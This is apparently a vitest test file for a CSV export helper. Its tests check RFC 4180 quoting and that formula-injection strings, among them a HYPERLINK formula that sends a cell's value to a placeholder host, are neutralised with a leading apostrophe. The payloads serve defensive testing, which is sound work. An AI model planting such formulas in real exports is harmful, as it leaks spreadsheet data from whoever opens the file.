import { describe, it, expect } from "vitest";
import { toCsv, type CsvColumn } from "../toCsv";

interface Row {
  name: string;
  price: number;
  note: string | null;
}

const cols: CsvColumn<Row>[] = [
  { header: "이름", value: (r) => r.name },
  { header: "가격", value: (r) => r.price },
  { header: "비고", value: (r) => r.note },
];

describe("toCsv", () => {
  it("헤더 + 데이터 행을 CRLF 로 직렬화", () => {
    const csv = toCsv([{ name: "A", price: 100, note: "x" }], cols);
    expect(csv).toBe("이름,가격,비고\r\nA,100,x");
  });

  it("쉼표/따옴표/개행 포함 셀을 RFC4180 으로 인용", () => {
    const csv = toCsv(
      [{ name: "a,b", price: 1, note: 'he said "hi"\nbye' }],
      cols
    );
    expect(csv).toBe(
      '이름,가격,비고\r\n"a,b",1,"he said ""hi""\nbye"'
    );
  });

  it("null/undefined 는 빈 문자열", () => {
    const csv = toCsv([{ name: "A", price: 0, note: null }], cols);
    expect(csv).toBe("이름,가격,비고\r\nA,0,");
  });

  it("빈 배열이면 헤더만 반환", () => {
    expect(toCsv([], cols)).toBe("이름,가격,비고");
  });

  // 관리자가 내려받는 CSV 에 고객이 쓴 취소 사유·이름이 들어간다. "=" 등으로 시작하면 엑셀·시트가
  // 수식으로 실행했다(보안 감사 csv-toCsv-formula-injection). OWASP 권고대로 작은따옴표를 붙여 글자로 만든다.
  it.each(["=1+1", "+1", "-2+3", "@SUM(1)", "\t=1", "\r=1"])("수식으로 시작하는 문자열 %j 은 글자로 바꾼다", (bad) => {
    const csv = toCsv([{ name: bad, price: 1, note: null }], cols);
    const cell = csv.split("\r\n")[1].split(",")[0];
    expect(cell.replace(/^"|"$/g, "").startsWith("'")).toBe(true);
  });

  it("HYPERLINK 수식도 인용과 함께 무력화된다", () => {
    const csv = toCsv([{ name: '=HYPERLINK("https://x.test/?d="&D2,"a")', price: 1, note: null }], cols);
    expect(csv.split("\r\n")[1]).toBe(`"'=HYPERLINK(""https://x.test/?d=""&D2,""a"")",1,`);
  });

  it("숫자 셀은 음수여도 그대로 둔다(금액 열이 숫자로 남아야 함)", () => {
    const csv = toCsv([{ name: "A", price: -1500, note: null }], cols);
    expect(csv).toBe("이름,가격,비고\r\nA,-1500,");
  });
});
